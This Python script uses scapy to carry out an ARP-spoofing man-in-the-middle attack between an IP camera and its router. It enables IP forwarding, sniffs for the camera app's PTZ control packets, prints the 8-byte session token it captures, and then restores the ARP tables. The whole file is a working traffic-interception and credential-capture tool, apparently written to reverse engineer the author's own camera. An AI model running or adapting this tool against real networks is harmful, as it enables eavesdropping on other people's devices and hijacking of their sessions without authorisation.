#!/usr/bin/env python3
"""Extract the PTZ session token from a camera by ARP MITM.

Usage:
  sudo python3 get_token.py --camera 192.168.1.xx --router 192.168.1.1

The script poisons the ARP tables, waits for a ccddeeff PTZ packet from
the cloud, prints the 8-byte session token, then restores and exits.
"""

import argparse
import os
import signal
import subprocess
import sys
import threading
import time

from scapy.all import ARP, Ether, IP, Raw, TCP, get_if_hwaddr, sendp, sniff


def get_mac(iface: str, ip: str) -> str:
    """Return MAC of an IP on the LAN via ARP, or raise."""
    from scapy.all import srp, ARP as ScARP, Ether as ScEther
    ans, _ = srp(ScEther(dst="ff:ff:ff:ff:ff:ff") / ScARP(pdst=ip),
                 iface=iface, timeout=3, verbose=False)
    if not ans:
        raise RuntimeError(f"No ARP reply from {ip}")
    return ans[0][1].hwsrc


def main():
    parser = argparse.ArgumentParser(description="Extract PTZ session token via ARP MITM")
    parser.add_argument("--camera", required=True,  metavar="IP",    help="Camera IP")
    parser.add_argument("--router", required=True,  metavar="IP",    help="Router/gateway IP")
    parser.add_argument("--iface",  default="en0",  metavar="IFACE", help="Network interface (default: en0)")
    parser.add_argument("--timeout", type=int, default=60,           help="Max seconds to wait (default: 60)")
    args = parser.parse_args()

    if os.geteuid() != 0:
        print("error: must run as root (sudo)", file=sys.stderr)
        sys.exit(1)

    iface      = args.iface
    camera_ip  = args.camera
    router_ip  = args.router
    our_mac    = get_if_hwaddr(iface)

    print(f"Resolving MACs on {iface}...")
    try:
        camera_mac = get_mac(iface, camera_ip)
        router_mac = get_mac(iface, router_ip)
    except RuntimeError as e:
        print(f"error: {e}", file=sys.stderr)
        sys.exit(1)

    print(f"  camera  {camera_ip}  {camera_mac}")
    print(f"  router  {router_ip}  {router_mac}")
    print(f"  us      {our_mac}")

    subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=1"],
                   check=True, capture_output=True)

    running     = True
    token_found = threading.Event()

    def restore():
        for target_ip, target_mac, real_ip, real_mac in [
            (camera_ip, camera_mac, router_ip, router_mac),
            (router_ip, router_mac, camera_ip, camera_mac),
        ]:
            try:
                pkt = Ether(dst=target_mac) / ARP(
                    op=2, pdst=target_ip, hwdst=target_mac,
                    psrc=real_ip, hwsrc=real_mac)
                sendp(pkt, iface=iface, count=4, verbose=False)
            except Exception:
                pass
        subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=0"],
                       capture_output=True)

    def spoof_loop():
        while running:
            for target_ip, target_mac, fake_ip in [
                (camera_ip, camera_mac, router_ip),
                (router_ip, router_mac, camera_ip),
            ]:
                pkt = Ether(dst=target_mac) / ARP(
                    op=2, pdst=target_ip, hwdst=target_mac,
                    psrc=fake_ip, hwsrc=our_mac)
                sendp(pkt, iface=iface, verbose=False)
            time.sleep(2)

    def on_packet(pkt):
        if not pkt.haslayer(IP) or not pkt.haslayer(TCP) or not pkt.haslayer(Raw):
            return
        if camera_ip not in (pkt[IP].src, pkt[IP].dst):
            return
        data = bytes(pkt[Raw])
        if len(data) >= 28 and data[:4] == bytes.fromhex("ccddeeff"):
            token = data[20:28].hex()
            print(f"\nSESSION_TOKEN = {token}")
            token_found.set()

    def on_signal(sig=None, frame=None):
        nonlocal running
        running = False

    signal.signal(signal.SIGINT,  on_signal)
    signal.signal(signal.SIGTERM, on_signal)

    threading.Thread(target=spoof_loop, daemon=True).start()
    threading.Thread(
        target=lambda: sniff(
            iface=iface,
            filter=f"host {camera_ip} and tcp and not port 554",
            prn=on_packet,
            store=False,
            stop_filter=lambda _: not running or token_found.is_set(),
        ),
        daemon=True,
    ).start()

    print(f"\nWaiting for PTZ traffic (timeout: {args.timeout}s)...")
    print("→ Open IPC360 app and move the camera now\n")

    try:
        deadline = time.time() + args.timeout
        while running and not token_found.is_set() and time.time() < deadline:
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        running = False
        print("\nRestoring ARP tables...", flush=True)
        restore()
        print("Done.")

    if not token_found.is_set():
        print("error: no token captured (timeout or no PTZ traffic)", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
